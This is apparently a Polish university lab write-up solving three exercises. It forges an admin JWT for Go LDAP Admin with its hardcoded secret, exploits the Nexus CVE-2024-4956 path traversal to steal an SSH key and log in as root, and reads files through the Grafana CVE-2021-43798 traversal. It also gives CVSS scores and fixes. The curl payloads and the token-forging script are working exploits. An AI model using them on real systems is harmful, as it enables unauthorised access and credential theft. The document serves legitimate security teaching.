# Powtórzenie praktyczne (lab10) — rozwiązania

Wybrane zadania z poprzednich labów (lista powtórzeniowa):
JWT 3.11 · Path Traversal 1.6/1.8 · RCE 5.4 · SSRF 2.4 · XFF 8.6/8.7 ·
Metasploit 4.8 · XSS 8.7 · CSRF 6.5/6.6.

---

# JWT 3.11 — Go LDAP Admin: hardcoded JWT secret (CWE-798)

> **Cel:** wykorzystać zaszyty na stałe (i słaby) sekret podpisujący JWT w
> Go LDAP Admin v0.6.0 — złamać sekret, sforgować token administratora
> (`ID=1`) i uzyskać dostęp do API admina.

| | |
|---|---|
| **Aplikacja** | Go LDAP Admin (`docker-compose-cwe-798-ex1.yaml`) → `http://127.0.0.1:8888` |
| **Logowanie** | `admin` / `123456` |
| **Podatność** | CWE-798 — hardcoded JWT signing secret |
| **Sekret** | **`secret key`** (z `/app/config.yml`) |
| **Błąd logiki** | JWT weryfikuje tylko `ID` usera; admin ma `ID=1` → wystarczy sforgować token z `ID=1` |

## a) Uruchomienie
```bash
cd ~/Desktop/cyberbezpieczenstwo/lab10_2026-12-14
sudo docker compose -f docker-compose-cwe-798-ex1.yaml up -d
```
Stack: `go-ldap-admin` + `openldap`. UI na `:8888` (interfejs po chińsku —
pomaga tłumaczenie Chrome). Dane LDAP w `./data/` (w `.gitignore`).

## b–e) Przechwycenie JWT
Po zalogowaniu (admin/123456) każde żądanie do `/api/...` niesie nagłówek
`Authorization: Bearer eyJ...`. Token złapany w Burp (HTTP history →
`GET /api/user/info` → nagłówek Authorization).

Payload tokenu (base64url-decode drugiej części):
```json
{"exp":1840448131,"identity":1,"orig_iat":1797248131,
 "user":"{\"ID\":1,...,\"username\":\"admin\",...}"}
```
Autoryzacja opiera się o `identity`/`user.ID` — admin to `ID=1`.

## f) Złamanie sekretu — Hashcat (tryb 16500)
```bash
echo "<caly_jwt>" > jwt.txt
hashcat -m 16500 -a 0 jwt.txt rockyou.txt
```
rockyou **nie trafił** (14 mln haseł, Exhausted) — bo to nie typowe hasło, lecz
stały klucz aplikacji ze spacją. Sekret odczytany wprost z zaszytej konfiguracji
(to jest istota CWE-798):
```bash
sudo docker exec go-ldap-admin sh -c 'grep -iE "jwt|key" /app/config.yml'
#   jwt:
#     key: secret key      <-- hardcoded signing secret
```
Weryfikacja Hashcatem z celnym słownikiem (1 wyraz):
```bash
printf 'secret key\n' > secret.lst
hashcat -m 16500 -a 0 jwt.txt secret.lst
# Status: Cracked  ->  ...:secret key
```

## g) Forging tokenu admina
Mając sekret, forguję świeży JWT z `identity=1` / `user={"ID":1}`
(payload wg wzoru z PDF). Czystym HMAC-SHA256, bez zależności:
```python
import hmac, hashlib, base64, json
b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=')
secret  = b"secret key"
header  = {"alg":"HS256","typ":"JWT"}
payload = {"exp":1840448131,"identity":1,"orig_iat":1797248131,"user":json.dumps({"ID":1})}
h = b64u(json.dumps(header,separators=(',',':')).encode())
p = b64u(json.dumps(payload,separators=(',',':')).encode())
s = b64u(hmac.new(secret, h+b'.'+p, hashlib.sha256).digest())
print((h+b'.'+p+b'.'+s).decode())
```
(To samo robi `jwt.io` albo `cwe-798-forge` z PDF — sekret `secret key`.)

## h) Dostęp do API admina sforgowanym tokenem
```bash
FORGED="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."   # token z kroku g
curl -s -o /dev/null -w "HTTP %{http_code}\n" -H "Authorization: Bearer $FORGED" \
  "http://127.0.0.1:8888/api/log/operation/list?username=&ip=&path=&status=&pageNum=1&pageSize=10"
```
Wynik:
```
HTTP 200    # z sforgowanym tokenem -> pelen dostep (zwraca logi operacji admina)
HTTP 401    # bez tokenu
```
![Sforgowany JWT → dostęp do /api/log/operation/list (200)](screeny/jwt_forged_200.png)

## i) Ocena krytyczności (CVSS 3.1 — propozycja)
Zaszyty, powszechnie znany sekret pozwala **bez znajomości hasła** sforgować
token administratora → pełne przejęcie konta admina (poufność/integralność/
dostępność):
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H  => 9.8 (Critical)
```
(jeśli przyjąć, że atakujący potrzebuje najpierw konta o niskich uprawnieniach:
`PR:L` → 8.8 High). Do weryfikacji na kalkulatorze NVD.

## Wariant alternatywny — forging w Burpie (rozszerzenie JWT Editor) 📝
Burp **nie łamie** HS256 (brak crackera — sekret bierzemy z hashcata/configu),
ale **edycję payloadu + podpisanie + replay** robi w całości:
1. Extensions → BApp Store → **JWT Editor** (działa też w Community).
2. JWT Editor → Keys → New **Symmetric Key**, pole `k` = base64url sekretu:
   `secret key` → `k = c2VjcmV0IGtleQ` → `{"kty":"oct","k":"c2VjcmV0IGtleQ"}`.
3. Żądanie do endpointu admina → **Send to Repeater**; w zakładce
   **„JSON Web Token"** ustaw `identity=1`, `user={"ID":1}`.
4. **Sign** → wybierz klucz symetryczny (`secret key`) → token przeliczony.
5. **Send** → `200` (logi admina); bez `Authorization` → `401`.

Przy realnej eskalacji wejściowym tokenem jest token **studenta** (niski priv),
w którym zmieniamy `ID`/`identity` na `1` i podpisujemy własnym kluczem.

## Na czym polega błąd
Klucz podpisujący JWT jest **zaszyty na stałe** w obrazie (`secret key`) i
wspólny dla wszystkich instalacji — każdy, kto go zna (odczyta z configu lub
złamie), może podpisać dowolny token. Dodatkowo aplikacja ufa `ID` z payloadu,
a admin ma stałe `ID=1` → trywialna eskalacja uprawnień.

## Jak naprawić
- **Losowy, unikalny sekret** per instalacja (zmienna środowiskowa/sekret
  menedżer), nigdy w kodzie/obrazie.
- Długi, wysokoentropijny klucz HS256 (lub podpis asymetryczny RS256).
- Nie opierać autoryzacji wyłącznie o pole z payloadu (`ID`); weryfikować rolę
  po stronie serwera względem bazy.

---

# Path Traversal 1.6 — Sonatype Nexus Repository (CVE-2024-4956, CWE-22)

> **Cel:** nieautoryzowany path traversal w Nexus Repository 3.67.1 — odczyt
> plików systemowych, znalezienie klucza SSH i zalogowanie się na serwer SSH.

| | |
|---|---|
| **Aplikacja** | Nexus 3.67.1 (`docker-compose-cve-2024-4956.yml`) → `http://127.0.0.1:4956` |
| **Serwer SSH** | `127.0.0.1:2022` (osobny kontener w tej samej sieci) |
| **Podatność** | CVE-2024-4956 — path traversal bez uwierzytelnienia |

## a) Uruchomienie
```bash
sudo docker compose -f docker-compose-cve-2024-4956.yml up -d
# Nexus (Java) wstaje ~1-2 min; sprawdz: curl -s -o /dev/null -w "%{http_code}" http://127.0.0.1:4956/
```
> Uwaga: port 2022 bywa zajety przez stare kontenery — zwolnic (`docker stop ...`).

## b) Odczyt plików przez path traversal
Payload: ciag zakodowanych `%2F` na poczatku + sekwencje `../`. **Kluczowe
`--path-as-is`** w curl, zeby klient nie "wyprostowal" sciezki:
```bash
PT="http://127.0.0.1:4956/%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F../../../../../../../../../../../.."
curl -s --path-as-is "$PT/etc/passwd"
```
Wynik (200) — m.in.:
```
root:x:0:0:root:/root:/bin/bash
nexus:x:200:200:Nexus Repository Manager user:/opt/sonatype/nexus:/bin/false
```

![Path traversal → /etc/passwd (200)](screeny/pt16_passwd.png)

## b) Znalezienie klucza SSH i logowanie
Home danych Nexusa to `nexus-data` (hint). Klucz prywatny znaleziony pod:
```bash
curl -s --path-as-is "$PT/nexus-data/.ssh/id_rsa" -o nexus_id_rsa   # 200
chmod 600 nexus_id_rsa
# klucz publiczny ma komentarz: root@localhost
```
Logowanie na serwer SSH jako **root** (klucz pasuje):
```bash
ssh -i nexus_id_rsa -p 2022 -o StrictHostKeyChecking=no root@127.0.0.1
# id -> uid=0(root) gid=0(root); hostname -> <kontener ssh_server>
```

![SSH jako root po wykradzeniu klucza](screeny/pt16_ssh_root.png)

## d) Ocena krytyczności (CVSS 3.1 — propozycja)
Nieuwierzytelniony odczyt dowolnych plików → kradziez klucza SSH → RCE/root na
powiazanym serwerze:
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N  => 7.5 (High)   # sam odczyt plikow
```
Z uwzglednieniem przejecia SSH (zmiana zakresu/pelna kontrola) realny wplyw jest
wyzszy. Do weryfikacji na kalkulatorze NVD.

## Na czym polega błąd (CWE-22)
Nexus niepoprawnie dekoduje zakodowane `%2F` w sciezce URL, pozwalajac wyjsc
poza katalog aplikacji i czytac dowolne pliki systemu — bez logowania.

## Jak naprawić
- Aktualizacja Nexus do wersji zalatanej (> 3.68.1).
- Kanoniczna normalizacja i walidacja sciezek; odrzucanie `../` i zakodowanych
  wariantow; serwowanie plikow tylko z dozwolonego katalogu (allowlist).
- Nie trzymac kluczy SSH w katalogach dostepnych aplikacji webowej.

---

# Path Traversal 1.8 — Grafana (CVE-2021-43798, CWE-22)

> **Cel:** arbitrary file read w Grafanie (8.0.0–8.3.0) przez endpoint
> serwowania plikow pluginow `/public/plugins/{plugin}/` — odczyt plikow
> systemowych bez uwierzytelnienia.

| | |
|---|---|
| **Aplikacja** | Grafana podatna (`docker.io/mazurkatarzyna/cve-2021-43798`) → `http://127.0.0.1:3000` |
| **Podatny endpoint** | `GET /public/plugins/<plugin>/<traversal>` |
| **Warunek** | payload **po** nazwie istniejacego pluginu (`graph`,`alertlist`,`text`), URL **nienormalizowany** (`--path-as-is`) |

## a) Uruchomienie
```bash
sudo docker run -dp 3000:3000 --name cve202143798 docker.io/mazurkatarzyna/cve-2021-43798:latest
# curl -s -o /dev/null -w "%{http_code}" http://127.0.0.1:3000/   -> 302
```

## b) Odczyt plikow (path traversal)
```bash
B="http://127.0.0.1:3000/public/plugins/alertlist/../../../../../../../../.."
curl -s --path-as-is "$B/etc/passwd"
curl -s --path-as-is "$B/etc/hosts"
curl -s --path-as-is "$B/etc/os-release"
curl -s --path-as-is "$B/proc/self/environ"
```
Wyniki:
```
/etc/passwd     -> root:x:0:0:root:/root:/bin/ash ...        (200)
/etc/hosts      -> 127.0.0.1 localhost ; 172.17.0.2 <id>     (200)
/etc/os-release -> Alpine Linux v3.14 (VERSION_ID=3.14.3)    (200)
/proc/self/environ -> 200, ale 0 B (patrz nizej)
```

![Grafana path traversal → /etc/passwd](screeny/pt18_passwd.png)

> **Dlaczego `/proc/self/environ` jest puste:** pliki w `/proc` raportuja rozmiar
> `0` w `stat`. Statyczny serwer Grafany (Go `http.ServeContent`) wysyla tyle
> bajtow, ile deklaruje `stat` -> dla procfs = 0. Traversal **dociera** do pliku
> (HTTP 200, nie 404), ale tresc sie nie streamuje. Zwykle pliki (`/etc/*`) maja
> poprawny rozmiar i czytaja sie w calosci.
>
> **Kluczowe `--path-as-is`:** bez tego curl sam "wyprostuje" `../` i payload
> nigdy nie dotrze do serwera (dostaniesz normalna strone pluginu).

## Enumeracja pluginow
Nazwa pluginu musi istniec. Wbudowane w Grafanie m.in.: `graph`, `alertlist`,
`text`, `table`, `dashlist`, `pie-chart`, `graphite`, `prometheus`, `mysql`,
`influxdb`, `stackdriver`, `cloudwatch`, `elasticsearch`. W Burp Intruder mozna
je fuzzowac w pozycji `<plugin>` i obserwowac, ktore daja 200.

## d) Ocena krytyczności (CVSS 3.1 — propozycja)
Nieuwierzytelniony odczyt dowolnych plikow (konfiguracja, klucze, sekrety):
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N  => 7.5 (High)
```
(oficjalnie CVE-2021-43798 oceniono 7.5). Do weryfikacji na kalkulatorze NVD.

## Na czym polega błąd (CWE-22)
Endpoint serwowania plikow pluginow doklejal sciezke z URL do katalogu pluginu
bez kanonicznej walidacji, pozwalajac na `../` i wyjscie poza katalog.

## Jak naprawić
- Aktualizacja Grafany do >= 8.3.1 (lub 8.0.7/8.1.8/8.2.7).
- Kanonikalizacja i walidacja sciezki; serwowanie tylko z katalogu pluginu
  (clean path + prefix check), odrzucanie `../`.
